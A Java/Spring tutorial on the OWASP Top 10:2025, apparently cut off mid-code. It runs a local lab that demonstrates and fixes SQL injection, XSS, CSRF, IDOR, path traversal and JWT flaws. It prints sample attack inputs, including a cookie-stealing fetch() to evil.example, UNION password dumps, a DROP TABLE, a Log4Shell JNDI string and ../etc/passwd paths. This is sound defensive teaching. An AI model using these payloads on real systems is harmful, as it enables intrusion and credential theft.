# Dev Essentials Day 19: OWASP Top 10 for Java developers (the 2025 list, SQL injection, XSS, CSRF, broken access control and IDOR, passwords, path traversal, security headers, JWT pitfalls, supply chain, and secure Spring Boot defaults)

**Goal:**
- Know the **OWASP Top 10:2025** list by heart, with one real example of each from Java/Spring work.
- **See** SQL injection succeed and fail on a real database: login bypass, `UNION` data theft, stacked queries, and what a `PreparedStatement` does and does **not** protect (`ORDER BY`, `LIKE`).
- **See** XSS on a real HTTP server and fix it with **context-aware output encoding** (HTML body, attribute, JavaScript string, URL) plus a Content Security Policy.
- **See** CSRF blocked by a per-session token, `SameSite` cookies and "no state change on GET".
- Fix **broken access control (IDOR)**: the owner comes from the session, never from the request.
- Store passwords with a **slow salted hash** (PBKDF2 / bcrypt / Argon2), compare secrets in **constant time**, guard file paths against `../`, and verify JWTs without the classic `alg: none` hole.
- Ready for: "What is SQL injection and how do you prevent it?", "Does a PreparedStatement stop all injection?", "XSS types and fixes?", "What is CSRF and why doesn't a REST API with JWT in a header need a CSRF token?", "What does SameSite do?", "How do you store passwords?", "What is IDOR?", "What's new in the OWASP Top 10 2025?", "How do you secure a Spring Boot API?".

**How this relates to the others:** [Day 10](day-10-sql-tuning-with-explain.md) and [Day 11](day-11-sql-window-functions-and-advanced-queries.md) wrote SQL; today you learn how glued SQL gets attacked. [Day 13](day-13-graphql.md) and [Day 12](day-12-grpc-and-protobuf.md) exposed APIs; access control applies to every one of them. [Day 18](day-18-elasticsearch-as-a-working-tool.md) returned highlights with `<em>` tags; Section 5 shows why the rest of that text must be escaped. Day 20 (Linux shell debugging) and Day 21 (DNS, TLS, HTTP/2–3) finish the security-and-operations block; TLS itself is Day 21.

**How this was verified, honestly:**
- **The OWASP list** comes from the official OWASP Top 10:2025 introduction page on GitHub (`OWASP/Top10`, `2025/docs/en/0x00_2025-Introduction.md`), read on 9 Dec 2026: the ranks, names and the "what changed" notes in Section 2 are from there. Everything else about OWASP is from memory.
- `OwaspLab.java` (JDK 21 + the **SQLite JDBC driver `sqlite-jdbc` 3.54.1.0** from Maven Central, SHA-1 checked, which reported SQLite **3.54.1**): a real in-memory SQLite database and a real **JDK `HttpServer` bound to 127.0.0.1 on a random free port**, attacked with the JDK `HttpClient`. 6 sections (SQL injection, passwords, path traversal, XSS with headers, CSRF, IDOR). It prints no port, token or timing, so **6 runs gave the same md5 (`575d5c05`)**. The server stops at the end of each run.
- `xcheck.py` compared `Sec.java` (the helpers the lab uses) with **independent Python standard-library code**: `escapeHtml` vs `html.escape` on **20,000** random strings: **0 differ**; the **unsafe glued login** on **4,000** random logins (classic payloads and random injection fragments) run by Java/sqlite-jdbc and by Python's `sqlite3` (SQLite 3.46.1, its own copy of the table): **0 differ**; the **prepared login**: **0 differ**; **PBKDF2** vs `hashlib.pbkdf2_hmac` on 300 random cases: **0 differ**; `safeResolve` vs a `posixpath` model on 4,000 paths: **0 differ**. Over those 4,000 logins the glued query let **541 logins in without the right password (483 of them as ADMIN)**; the prepared query let in **0**, and all 541 genuine logins worked. Test of the test: with every 100th Java answer spoiled it counted **exactly 200 / 40 / 40 / 3 / 40**. Seed 77: **0 differ** everywhere again.
- **Practice:** 12 problems; the 6 Java solutions match independent Python on **6,000 random inputs (0 mismatches)**; C1 matches the real `urllib.parse.quote` (0/1,000), C2's literals read back by the real SQLite engine equal the input (1,000/1,000), C6 matches **PyJWT 2.15.1** `jwt.decode` (0/1,000); planted bugs caught **187 / 210 / 91 / 23 / 45 / 20**, each equal to its Python bug model (500/500).
- **Fixes after a run (disclosed):**
  - The first `xcheck.py` run crashed: my Java runner split `"E "` (an empty string's hex) into one field. Fixed with `split(" ", -1)`.
  - The next run gave **15 differences** on the unsafe login. All 15 had a `;` that made the glued text **two statements**: Python's `sqlite3` refuses (`You can only execute one statement at a time`), while **sqlite-jdbc's `executeQuery` silently runs only the first statement**. That's a real driver difference, not a bug in either side; I made the Python model run the first complete statement (found with `sqlite3.complete_statement`) and then it was 0. I also added 9 classic payloads to the generator, because random fragments almost never formed a working attack (the first run showed only **1** bypass).
  - The lab's first draft said `executeUpdate` with two statements ran "only the first". The real output showed ravi's role became **ADMIN**, which only the **second** statement sets: **`executeUpdate` ran both**. I corrected the printed sentence (Section 3 explains why this matters).
  - I replaced a muddled lab line about HTML-escaping inside `<script>` with a clear one (the backslash case).
  - Practice: the first mutant run caught C3's bug on only 2 inputs and C5's on 1, because the generators rarely produced a sibling folder like `files2` or a failure exactly 600 s old. I strengthened both (91 and 45 now). An intermediate C5 generator could produce events slightly out of time order; fixed and checked on 3,000 inputs. My first `verify.py` didn't unescape `\\` in Java string literals and couldn't read C6's `main`; rewritten.
- **From memory, not run on the box:** Spring Security configuration (Section 11), browser behaviour (SameSite defaults, CSP enforcement: the lab shows the headers, no browser ran them), OWASP Dependency-Check/Snyk, MySQL Connector/J's multi-statement setting, bcrypt/Argon2 parameters, and the GPU guess rates in practice A1.

---

## 1. Words you need today
> **In one line:** security bugs happen where **untrusted data** crosses into a place that **interprets** it (SQL, HTML, a shell, a file path) or where the app **forgets to check who is asking**.
>
> **Picture:** a bank clerk who reads aloud whatever is written on a slip, including "and also open the vault".

- **OWASP:** the Open Worldwide Application Security Project, a non-profit that publishes the **Top 10** list of web application risks, cheat sheets and tools.
- **Vulnerability:** a weakness an attacker can use. **Exploit:** the actual attack. **Payload:** the malicious input.
- **Untrusted input:** anything the user (or another system) controls: URL, form fields, headers, cookies, JSON bodies, file names, even data you stored earlier from a user.
- **Injection:** untrusted data is mixed into a command or query so that part of it is treated as **code**.
- **SQL injection (SQLi):** injection into SQL.
- **XSS (cross-site scripting):** injection into a web page, so the attacker's JavaScript runs in the victim's browser.
- **CSRF (cross-site request forgery):** an evil site makes the victim's browser send a request to your site, **with the victim's cookies attached**.
- **IDOR (insecure direct object reference):** changing an id in the request (`/docs/102`) gives access to someone else's data.
- **Authentication:** who are you? **Authorization:** what are you allowed to do?
- **Session:** the server remembers a logged-in user by a random **session id**, usually in a cookie.
- **Hash:** a one-way fingerprint of data. **Salt:** random bytes added per user so equal passwords get different hashes. **Slow hash / KDF (key derivation function):** a hash designed to be expensive (PBKDF2, bcrypt, scrypt, Argon2).
- **Encoding vs escaping vs encryption:** encoding changes representation (Base64, URL encoding); escaping makes special characters harmless in one context (`<` → `&lt;`); encryption hides data with a key. Base64 is **not** security.
- **CSP (Content Security Policy):** a response header that tells the browser which scripts it may run.
- **JWT (JSON Web Token):** a signed token `header.payload.signature` that carries claims like the user id and expiry.
- **Constant-time comparison:** comparing secrets in a time that doesn't depend on where the first difference is, so an attacker can't guess byte by byte.
- **Threat model:** a list of what you protect, from whom, and how they could attack.

## 2. The OWASP Top 10:2025 (from the official list)
> **In one line:** the ten most important web-app risk categories, ranked from contributed test data plus a community survey.
>
> **Picture:** the "most common causes of accidents" poster at a construction site: not every danger, but the ones that hurt most people.

| Rank | Category | One Java/Spring example |
|---|---|---|
| A01 | **Broken Access Control** (now also includes **SSRF**) | `/api/docs/{id}` returns any document (Section 7); a `@PreAuthorize` forgotten on one endpoint; the server fetching any URL a user gives (SSRF) |
| A02 | **Security Misconfiguration** (up from #5) | Actuator `/env` and `/heapdump` exposed, default passwords, stack traces in responses, Elasticsearch on 0.0.0.0 without security (Day 18) |
| A03 | **Software Supply Chain Failures** (new; widens 2021's "Vulnerable and Outdated Components") | an old Log4j 2 (Log4Shell, 2021), a typo-squatted Maven/npm package, an unpinned CI action, a compromised build server |
| A04 | **Cryptographic Failures** | MD5/SHA-1 or unsalted SHA-256 for passwords, HTTP instead of HTTPS, keys in Git, `Random` for tokens |
| A05 | **Injection** (SQL injection to XSS) | string-glued SQL/JPQL/HQL, unescaped output in JSP/Thymeleaf `th:utext`, `Runtime.exec` with user input, LDAP/OGNL/SpEL injection |
| A06 | **Insecure Design** | a password reset that emails a guessable code with unlimited tries; no rate limit on OTP; business logic that lets a price be negative |
| A07 | **Authentication Failures** (renamed from "Identification and Authentication Failures") | no lockout or throttling (practice C5), session id not rotated after login, weak "remember me", JWT accepted with `alg: none` (practice C6) |
| A08 | **Software or Data Integrity Failures** | Java deserialization of untrusted bytes (`ObjectInputStream`), auto-updates without signature checks, trusting a client-side "isAdmin" field |
| A09 | **Security Logging & Alerting Failures** | failed logins not logged or never alerted; passwords or tokens written to logs |
| A10 | **Mishandling of Exceptional Conditions** (new) | "failing open" (an exception in the permission check lets the request through), error messages leaking SQL or stack traces, half-finished transactions |

What changed from 2021 (from the official page): two new categories (A03 supply chain, A10 exceptional conditions), SSRF folded into A01, misconfiguration up to #2, cryptographic failures down to #4, injection down to #5 (it is still the category with the most CVEs: XSS is frequent with lower impact, SQL injection rarer with high impact).

## 3. SQL injection (Section 1 of the output, a real SQLite database)
> **In one line:** never glue user text into SQL; send the SQL with `?` placeholders and the values separately, so the database never parses the values as SQL.
>
> **Picture:** a form with boxes. The clerk reads what's in the "name" box only as a name, even if it says "and give me the vault key".

The table: `users(id, name, pass, role)` with admin/S3cret!/ADMIN, vicky/chennai@26, ravi/kochi#1, O'Brien/it's me (plain-text passwords **only** to make the demo readable; Section 8 stores them properly). Real output:
```
  name=vicky              pass=chennai@26     unsafe [2|vicky|USER]                    safe [2|vicky|USER]
  name=vicky              pass=wrong          unsafe []                                safe []
  name=admin'--           pass=anything       unsafe [1|admin|ADMIN]                   safe []
  name=' OR '1'='1' --    pass=x              unsafe [1|admin|ADMIN, 2|vicky|USER, 3|ravi|USER, 4|O'Brien|USER]   safe []
  name=x' OR 'a'='a       pass=x' OR 'a'='a   unsafe [all four users]                  safe []
  name=x' UNION SELECT 1, name || ':' || pass, role FROM users --   pass=   unsafe [1|O'Brien:it's me|USER, 1|admin:S3cret!|ADMIN, 1|ravi:kochi#1|USER, 1|vicky:chennai@26|USER]   safe []
  name=O'Brien            pass=it's me        unsafe error                             safe [4|O'Brien|USER]
```
(Columns shortened here; the full lines are in Section 13.)

**Dry run of `admin'--`:**
1. The code builds `"... WHERE name = '" + name + "' AND pass = '" + pass + "'"`.
2. With name `admin'--` the SQL text becomes: `SELECT id, name, role FROM users WHERE name = 'admin'--' AND pass = 'anything'`.
3. The `'` after `admin` **closes** the string early. `--` starts a SQL comment, so `' AND pass = 'anything'` is ignored.
4. The database runs `WHERE name = 'admin'` → the admin row → **logged in as ADMIN without a password**.
5. With the `PreparedStatement`, the SQL text is fixed: `WHERE name = ? AND pass = ?`. The driver sends `admin'--` as a **value**; the database compares the name column with the 8-character string `admin'--`. No row. Safe.

- **`' OR '1'='1' --`** makes the condition always true → every row; a login that takes "the first row" logs you in as admin (id 1).
- **`UNION SELECT`** appends the attacker's own query: the real output printed **every user's password**. Any search box or report filter that glues SQL can leak whole tables this way, not just logins.
- **`O'Brien`**: the honest user with an apostrophe gets an **SQL error** from the glued query. Escaping bugs and injection holes are the same bug; a prepared statement fixes both.
- **Stacked queries** (`vicky'; DROP TABLE users; --`): the real result was `[2|vicky|USER]` and the table still had 4 rows, because **sqlite-jdbc's `executeQuery` compiles only the first statement and silently ignores the rest**. But **`executeUpdate` with two statements ran both** (ravi's role became ADMIN, which only the second statement sets). So whether a stacked `; DROP TABLE` works depends on the driver and the method: never rely on that. (From memory: MySQL Connector/J refuses multiple statements unless you set `allowMultiQueries=true`; PostgreSQL's JDBC driver allows them in a plain `Statement`.) And Python's `sqlite3` refuses two statements with an error (found by the cross-check).
- **What a `?` can't do** (real output):
  - **Column names, table names, `ORDER BY`, `ASC/DESC`** can't be parameters (a `?` is a value). Use an **allowlist**: `Set.of("id", "name", "role").contains(sort)` → `false` for `name; --` → fall back to a default.
  - **`LIKE ?` with the user typing `%`** returned **every user**: `%` and `_` are wildcards even inside a bound value. Escape them (`\%`, `\_`) and add `ESCAPE '\'`: real result `[]`. Not an injection, but a data leak or a slow full scan.
- **JPA / Hibernate:** `em.createQuery("FROM User WHERE name = '" + name + "'")` is **JPQL injection**: same bug. Use `:name` parameters, Spring Data derived queries or the Criteria API. `@Query("... WHERE name = :name")` is safe; `@Query(nativeQuery = true)` with string concatenation is not.
- **Second-order injection:** a value stored safely today and glued into SQL by a nightly job tomorrow. "It came from our own database" doesn't make it trusted.
- **Defence in depth:** the application's DB user should not own the schema (no `DROP`), and should see only its tables. Input validation (an id must be digits) helps, but **parameters are the fix**.

**Built-in inside: what `PreparedStatement` does.** `prepareStatement(sql)` sends (or keeps) the SQL text with placeholders; the database **parses and plans it once**; `setString(1, v)` only attaches a value to slot 1; `executeQuery()` sends the values as data. In SQLite this is `sqlite3_prepare_v2` then `sqlite3_bind_text`; the value never goes through the SQL parser, so no character in it can change the query's structure. (Some drivers emulate preparation on the client by escaping, e.g. MySQL Connector/J by default, from memory; it is still safe because the driver escapes correctly for that server.) Cost: one parse per prepare, O(1) per bind.

## 4. Passwords and secrets (Section 2 of the output)
> **In one line:** store `salt + slowHash(password, salt)`, never the password, never a fast hash; compare with a constant-time function.
>
> **Picture:** a lock that takes a full second to try each key: nothing for the owner, a lifetime for a thief with a million keys.

Real output:
```
  hash(chennai@26) = c3b8cc56a2e3ee1a26cdbc3d4cdb434a... (600,000 iterations, 32 bytes)
  same password again equal? true | one character different equal? false | first bytes 4039664ec3dd3ccf
```
- **PBKDF2-HMAC-SHA256** is built into the JDK: `SecretKeyFactory.getInstance("PBKDF2WithHmacSHA256").generateSecret(new PBEKeySpec(pw, salt, iterations, 256))`. The cross-check matched Python's `hashlib.pbkdf2_hmac` on 300 random cases.
- **Inside PBKDF2:** U1 = HMAC(password, salt ‖ block number); U2 = HMAC(password, U1); ... up to U_iterations; the output block is U1 XOR U2 XOR ... XOR Un. So 600,000 iterations = 600,000 HMAC-SHA256 calls per guess: O(iterations) time, O(1) memory. That memory-light design is why GPUs can still attack PBKDF2 in parallel; **bcrypt** (memory-ish) and **Argon2id** (memory-hard) resist GPUs better. In Spring, use `PasswordEncoderFactories.createDelegatingPasswordEncoder()` (bcrypt by default, stores `{bcrypt}$2a$10$...` with the algorithm id so you can upgrade later) (from memory). OWASP's cheat sheet suggests 600,000 iterations for PBKDF2-HMAC-SHA256 (from memory).
- **The salt** in the lab is fixed **only** so the output repeats; in real code: 16 random bytes from `SecureRandom` per user, stored next to the hash.
- **Why fast hashes fail** (practice A1, rule-of-thumb GPU rate): all 8-character passwords with unsalted SHA-256 fall in **about 3.5 days** at 10¹⁰ guesses/s; with 600,000 PBKDF2 iterations it's about **5,800 years**. But a **top-10,000 common-password list takes 0.6 s per user even with PBKDF2**: slow hashing doesn't save `Password@123`. Also block common passwords at signup and use MFA.
- **Constant-time comparison:** `MessageDigest.isEqual(a, b)` checks every byte (for equal lengths) instead of stopping at the first difference like `Arrays.equals` or `String.equals`. Use it for hashes, HMACs, CSRF tokens and API keys.
- **Random tokens:** `SecureRandom` (cryptographically strong), never `java.util.Random` or `Math.random()` (predictable from a few outputs). 32 random bytes → 43 Base64url characters (the lab's CSRF token).
- **Secrets in code:** no passwords or keys in Git (`application.yml` in the repo); use environment variables, Kubernetes Secrets (Day 1: base64 is not encryption) or a vault, and rotate anything that was ever committed.

## 5. XSS: cross-site scripting (Section 4 of the output, a real HTTP server)
> **In one line:** when you put user text into HTML, **encode it for the exact spot** it goes (body, attribute, JavaScript, URL), and add a CSP as a second wall.
>
> **Picture:** a notice board where people pin messages; if you pin someone's message without putting it behind glass, they can pin a fake "pay here" sign.

Real output:
```
  unsafe page: <p>Results for <script>fetch('//evil.example/?c='+document.cookie)</script></p>
  safe page:   <p>Results for &lt;script&gt;fetch(&#x27;//evil.example/?c=&#x27;+document.cookie)&lt;/script&gt;</p><input value="..."><script>var q = "\u003cscript\u003e...";</script>
  attribute payload, safe page:  value="&quot; autofocus onfocus=&quot;alert(1)"
  </script> payload inside the script block, safe page: var q = "\u003c/script\u003e\u003cscript\u003ealert(1)\u003c/script\u003e";</script>
  HTML escaping is the WRONG tool inside a JS string: input \ gives  var q = "\";  (the backslash eats the closing quote: broken script) | jsString gives  var q = "\\";
```
- **The attack:** the unsafe page echoed `<script>fetch('//evil.example/?c='+document.cookie)</script>` as real HTML. In a browser it would run and send the victim's cookies (unless `HttpOnly`) to the attacker. A link with that `?q=` sent to a colleague is enough: **reflected XSS**.
- **Three kinds:** **reflected** (the payload is in the request and echoed back), **stored** (saved in the database, e.g. a document title in MACK-DMS, and shown to every viewer: the worst), **DOM-based** (front-end JavaScript puts URL data into `innerHTML`; the server never sees it).
- **The fix is context-aware output encoding:**
  - **HTML body and quoted attributes:** escape `& < > " '` → `&amp; &lt; &gt; &quot; &#x27;` (`escapeHtml`, matched `html.escape` on 20,000 strings). `&` first, otherwise you'd escape your own escapes. Always **quote** attribute values: unquoted, a space is enough to break out.
  - **Inside `<script>` (a JavaScript string):** JSON-style encoding with `\uXXXX` for `< > & '` (`jsString`), so `</script>` can't close the block (real output above) and quotes and backslashes can't end the string. HTML escaping is wrong here: the browser doesn't decode `&quot;` inside a script, and a backslash (real output) breaks out. Better still: put data in a `data-` attribute (HTML-escaped) or a JSON endpoint, not inline script.
  - **URL parameters:** percent-encode the value (practice C1, matched `urllib.parse.quote`), and for `href` values allow only `http:`/`https:` (block `javascript:` URLs).
  - **Never** put user data into an event handler (`onclick="..."`), `<style>`, or a script's code outside a string.
- **Templates do it for you if you let them:** Thymeleaf `th:text` escapes, `th:utext` doesn't; JSP `<c:out>` escapes, raw `${}` in old JSP doesn't; React escapes `{value}`, `dangerouslySetInnerHTML` doesn't; Angular sanitises `[innerHTML]` (from memory). Code review rule: every "raw/unescaped" output needs a reason.
- **When users may send HTML** (rich-text comments): don't write your own filter; use a sanitizer with an allowlist (OWASP Java HTML Sanitizer, from memory).
- **CSP:** the safe page sent `Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none'` (real headers above). With `script-src 'self'` and no `'unsafe-inline'`, a browser refuses inline scripts and scripts from other sites, so even a missed escape can't easily run. (My safe page's own inline `<script>` would be blocked too by that CSP: real apps move scripts to files or use nonces.) The unsafe page had **no** CSP.
- **Other headers seen:** `X-Content-Type-Options: nosniff` (no guessing a text file is a script), `X-Frame-Options: DENY` / `frame-ancestors 'none'` (no clickjacking in an iframe), `Referrer-Policy: no-referrer` (don't leak URLs with tokens), plus `Strict-Transport-Security` on HTTPS (Day 21). Cookies: `HttpOnly` (JavaScript can't read it), `Secure` (HTTPS only), `SameSite` (next section).

## 6. CSRF: cross-site request forgery (Section 5 of the output)
> **In one line:** the browser attaches your site's cookies to requests **started by other sites**, so a state-changing request must carry something an evil site can't know: a **CSRF token**.
>
> **Picture:** someone slips a signed withdrawal slip into your bag; the bank sees your signature (the cookie) but checks for the secret code only you were given at the counter (the token).

Real output:
```
  login -> 200 | cookie attributes: Path=/; HttpOnly; Secure; SameSite=Lax
  token length 43 characters (32 random bytes, base64url) | different per session? true
  evil site's auto-submitted form: cookie, no token    -> 403 CSRF token missing or wrong
  cookie + a token from ANOTHER session                -> 403 CSRF token missing or wrong
  GET /transfer?to=3&amount=500 (an <img> tag)         -> 405 POST only
  no cookie, right token                               -> 401 login first
  the real form: cookie + its token                    -> 200 sent 100
  balances: vicky 900, ravi 1100
```
**Dry run of the attack (what the lab simulates):**
1. Vicky is logged in to the bank; her browser holds `SID=...`.
2. She opens `evil.example`, which contains `<form method=post action=https://bank/transfer><input name=to value=3><input name=amount value=500></form><script>form.submit()</script>`.
3. Her browser sends the POST **with her cookie** (if SameSite allows it). The server sees a valid session.
4. Without a token check, money moves. With the check: the form has no `csrf` field (the evil site can't read the bank's pages to learn it: the **same-origin policy**), so **403**.
5. A token stolen from another session doesn't work either (tokens are per session, compared in constant time).

- **The token pattern:** the server stores a random token in the session and puts it in every form (`<input type=hidden name=csrf>`) or a meta tag for AJAX (`X-CSRF-TOKEN` header). Spring Security does this by default for session-based apps (`CsrfFilter`, `_csrf` in Thymeleaf forms) (from memory).
- **`SameSite` cookies (practice C4):** `Strict` = never sent on cross-site requests; `Lax` = sent only on top-level **GET** navigations (clicking a link), not on cross-site POSTs, images or fetches; `None` = always sent, and **requires `Secure`** (otherwise browsers reject the cookie). Modern browsers treat cookies without a SameSite attribute as `Lax` (Chrome since 2020, from memory). Lax stops the classic auto-POST attack; it's a strong second wall, not a replacement for tokens (sub-domains count as same-site, older browsers).
- **Never change state on GET:** the real GET /transfer → 405. Otherwise `<img src=https://bank/transfer?to=3&amount=500>` is an attack, and SameSite=Lax lets top-level GETs through.
- **REST APIs with a token in the `Authorization` header** (not a cookie) aren't vulnerable to CSRF: the browser doesn't attach that header automatically. That's why Spring APIs with JWT bearer tokens usually disable CSRF. **If the JWT is in a cookie, CSRF is back.**
- **CORS is not CSRF protection:** CORS controls who can **read** responses in JavaScript; a simple form POST is still **sent**. A misconfigured `Access-Control-Allow-Origin: *` with credentials is its own vulnerability (browsers refuse that exact combination, but reflecting any `Origin` with credentials is the real-world bug).

## 7. Broken access control and IDOR (Section 6 of the output)
> **In one line:** for every request, the **server** decides whether **this user** may do **this action** on **this object**, using identity from the session, never from the request.
>
> **Picture:** a hotel key card opens only your room, even if you type someone else's room number on the door.

Real output:
```
  /docs-unsafe/102 -> [Ravi payslip] (no login even needed)
  /docs/102 as vicky -> 404 not found | /docs/101 as vicky -> 200 [Vicky offer letter]
```
- The unsafe endpoint trusted the id in the URL. The fixed one runs `WHERE id = ? AND owner = ?` with the owner **from the session**. Returning **404** (not 403) doesn't confirm that document 102 exists.
- **Where IDOR hides in Spring apps:** `@GetMapping("/orders/{id}") findById(id)` with no ownership check; a `userId` field in the JSON body that the server trusts; admin endpoints protected only by "the button is hidden in the UI"; GraphQL resolvers that skip the check on nested fields (Day 13); file downloads by path; bulk endpoints (`/export?ids=1,2,3`).
- **Fixes:** deny by default; check ownership in the service/repository layer (`findByIdAndOwnerId`), `@PreAuthorize("@docSecurity.canRead(#id, authentication)")` (from memory), random UUIDs instead of sequential ids (helps, but is **not** access control), tests that call each endpoint as the wrong user.
- **Mass assignment:** binding a request JSON straight onto an entity lets a user send `"role":"ADMIN"`. Use request DTOs with only the allowed fields.
- **SSRF (now part of A01):** an endpoint that fetches a user-given URL ("import from URL", webhooks, PDF renderers) can be pointed at `http://169.254.169.254/` (cloud metadata with credentials, Day 3) or internal services. Allowlist hosts, resolve and block private IP ranges, disable redirects, and use IMDSv2 on AWS.

## 8. Path traversal (Section 3 of the output)
> **In one line:** resolve the user's path against the base folder, **normalise**, then check it is still inside the base **by path elements**.

Real output:
```
  reports/a.pdf              -> /srv/dms/files/reports/a.pdf
  ../../../etc/passwd        -> REJECTED
  reports/../../files2/x     -> REJECTED
  /etc/passwd                -> REJECTED            ← resolve() with an absolute path REPLACES the base
  a/./b/../c.pdf             -> /srv/dms/files/a/c.pdf
  ..                         -> REJECTED
  .                          -> /srv/dms/files
  the string-prefix trap: "/srv/dms/files2/x".startsWith("/srv/dms/files") = true but Path.startsWith = false
```
- **Built-ins inside:** `Path.resolve(other)` joins (and returns `other` if it's absolute); `normalize()` removes `.` and folds `name/..` purely on the text (O(n) in the number of elements, no disk access); `Path.startsWith(Path)` compares **whole elements**, so `/srv/dms/files2` is not inside `/srv/dms/files`, unlike `String.startsWith` (the real trap above; practice C3's planted bug). Simple equivalent: split on `/`, use a stack (`..` pops), join, then compare with `base + "/"`.
- **Symlinks:** `normalize()` doesn't follow links; a symlink inside the base pointing outside still escapes. For uploads, `toRealPath()` after the file exists, or better: **never use the user's file name**: store files under a generated id and keep the original name in the database.
- **Zip Slip:** extracting an archive whose entries are named `../../app/start.sh`. Apply the same check to every entry name.

## 9. JWT pitfalls (practice C6)
> **In one line:** decide the algorithm and key on the **server**; verify the signature before trusting any claim; check `exp`.

- A JWT is `base64url(header).base64url(payload).base64url(signature)`; the payload is **readable by anyone** (Base64 isn't encryption): never put secrets in it.
- **`alg: none`:** some old libraries accepted an unsigned token if the header said `"alg":"none"`. Always pass the expected algorithm list (`algorithms=['HS256']` in PyJWT; in Java, Spring Security's `NimbusJwtDecoder` with a fixed key, or jjwt's `verifyWith(key)`, from memory). Practice C6 rejects `none`, `HS512` and `RS256` when it expects HS256 and agreed with PyJWT 2.15.1 on 1,000 tokens.
- **Algorithm confusion:** a server expecting RS256 (public/private key) that also accepts HS256 can be fooled into using the **public key as an HMAC secret**. Same fix: fixed algorithm.
- **HMAC secrets** must be long random bytes (PyJWT warned that the test keys `k1`/`k2` were too short, which is right).
- **Logout and revocation:** a JWT is valid until `exp`; keep access tokens short (5–15 minutes) with refresh tokens you can revoke, or keep a deny-list.
- **Storage in the browser:** in `localStorage` it's readable by any XSS; in an `HttpOnly` cookie it's safe from XSS reading but needs CSRF protection (Section 6). Pick one and defend it.

## 10. The other categories in practice
- **A02 Security Misconfiguration:** Spring Boot Actuator: expose only `health` and `info` publicly (`management.endpoints.web.exposure.include=health,info`), never `env`, `heapdump`, `loggers` without auth; `server.error.include-stacktrace=never`; disable directory listing; remove default accounts; don't run as root in containers (Day 2); close Elasticsearch/Redis/Mongo ports to the internet (Day 18).
- **A03 Supply chain:** `mvn dependency:tree`, OWASP Dependency-Check or Snyk/Dependabot in CI (Day 4), pin versions and CI action SHAs, verify checksums (this whole track checks SHA-1/SHA-256/SHA-512 of every download), a private Maven proxy, SBOMs (CycloneDX). The Log4Shell lesson (CVE-2021-44228): one logging call `log.info("{}", userAgent)` with `${jndi:ldap://...}` gave remote code execution in Log4j 2.0–2.14.1 (from memory).
- **A04 Cryptographic failures:** TLS everywhere (Day 21), AES-GCM for data at rest, never ECB mode, never your own crypto, keys in a KMS.
- **A06 Insecure design:** threat-model features (password reset, OTP, file upload, payments); rate limits (practice C5); limits on quantities and amounts; re-authentication for sensitive actions.
- **A08 Integrity:** never `ObjectInputStream.readObject()` on untrusted data (gadget chains → remote code execution); use JSON with explicit DTOs; Jackson default typing off (from memory); verify signatures of updates and artifacts.
- **A09 Logging & alerting:** log logins (success and failure), access-control denials and admin actions with user, IP and time; **never log passwords, tokens, OTPs or full card numbers**; alert on spikes; protect logs from log injection (newlines in user input forging log lines: encode `\r\n`).
- **A10 Exceptional conditions:** **fail closed**: `try { allowed = check(...) } catch (Exception e) { allowed = false; }`, never the reverse; generic error messages to users with a correlation id, details only in logs; roll back transactions on failure (`@Transactional`).

## 11. Secure Spring Boot defaults (from memory, not run on the box)
```java
@Configuration @EnableMethodSecurity
class SecurityConfig {
    @Bean SecurityFilterChain api(HttpSecurity http) throws Exception {
        http.authorizeHttpRequests(a -> a
                .requestMatchers("/actuator/health", "/login").permitAll()
                .requestMatchers("/admin/**").hasRole("ADMIN")
                .anyRequest().authenticated())                       // deny by default
            .csrf(Customizer.withDefaults())                         // keep it for cookie sessions; disable only for pure bearer-token APIs
            .headers(h -> h.contentSecurityPolicy(c -> c.policyDirectives("default-src 'self'; object-src 'none'; frame-ancestors 'none'")))
            .sessionManagement(s -> s.sessionFixation(f -> f.changeSessionId()));   // new session id after login (the default)
        return http.build();
    }
    @Bean PasswordEncoder passwordEncoder() { return PasswordEncoderFactories.createDelegatingPasswordEncoder(); }   // {bcrypt}...
}
```
- Plus: validation with `@Valid` on request DTOs, `@PreAuthorize` for object-level rules, CORS configured per origin, Actuator locked down, dependency scanning in CI, secrets from the environment.

## 12. The helpers: `Sec.java`
```java
import java.nio.charset.StandardCharsets;
import java.nio.file.*;
import java.security.MessageDigest;
import java.sql.*;
import java.util.*;
import javax.crypto.SecretKeyFactory;
import javax.crypto.spec.PBEKeySpec;

// Day 19 helpers (JDK + the SQLite JDBC driver): the safe and the unsafe versions side by side, so the lab and the cross-check use the same code.
public class Sec {
    // ---- XSS: escape for an HTML body or a QUOTED attribute value (the 5 characters OWASP lists) ----
    static String escapeHtml(String s) {
        StringBuilder b = new StringBuilder(s.length() + 16);
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            switch (c) {
                case '&' -> b.append("&amp;");    // first, or you would escape your own escapes twice
                case '<' -> b.append("&lt;");
                case '>' -> b.append("&gt;");
                case '"' -> b.append("&quot;");
                case '\'' -> b.append("&#x27;");
                default -> b.append(c);
            }
        }
        return b.toString();
    }
    // ---- XSS in a <script> block: JSON string encoding that also hides < > & so "</script>" can't close the block ----
    static String jsString(String s) {
        StringBuilder b = new StringBuilder("\"");
        for (char c : s.toCharArray()) {
            if (c == '"' || c == '\\') b.append('\\').append(c);
            else if (c < 0x20 || c == '<' || c == '>' || c == '&' || c == '\'' || c == 0x2028 || c == 0x2029) b.append(String.format("\\u%04x", (int) c));
            else b.append(c);
        }
        return b.append('"').toString();
    }
    // ---- SQL injection ----
    static Connection db() throws SQLException {
        Connection c = DriverManager.getConnection("jdbc:sqlite::memory:");
        try (Statement s = c.createStatement()) {
            s.executeUpdate("CREATE TABLE users(id INTEGER PRIMARY KEY, name TEXT, pass TEXT, role TEXT)");
            s.executeUpdate("INSERT INTO users VALUES (1,'admin','S3cret!','ADMIN'),(2,'vicky','chennai@26','USER'),(3,'ravi','kochi#1','USER'),(4,'O''Brien','it''s me','USER')");
            s.executeUpdate("CREATE TABLE docs(id INTEGER PRIMARY KEY, owner INTEGER, title TEXT)");
            s.executeUpdate("INSERT INTO docs VALUES (101,2,'Vicky offer letter'),(102,3,'Ravi payslip'),(103,1,'Board minutes')");
        }
        return c;
    }
    static String rows(ResultSet r) throws SQLException {
        List<String> out = new ArrayList<>(); int n = r.getMetaData().getColumnCount();
        while (r.next()) { List<String> row = new ArrayList<>(); for (int i = 1; i <= n; i++) row.add(String.valueOf(r.getObject(i))); out.add(String.join("|", row)); }
        return out.toString();
    }
    static String loginUnsafe(Connection c, String name, String pass) {      // DON'T: user input glued into the SQL text
        String sql = "SELECT id, name, role FROM users WHERE name = '" + name + "' AND pass = '" + pass + "'";
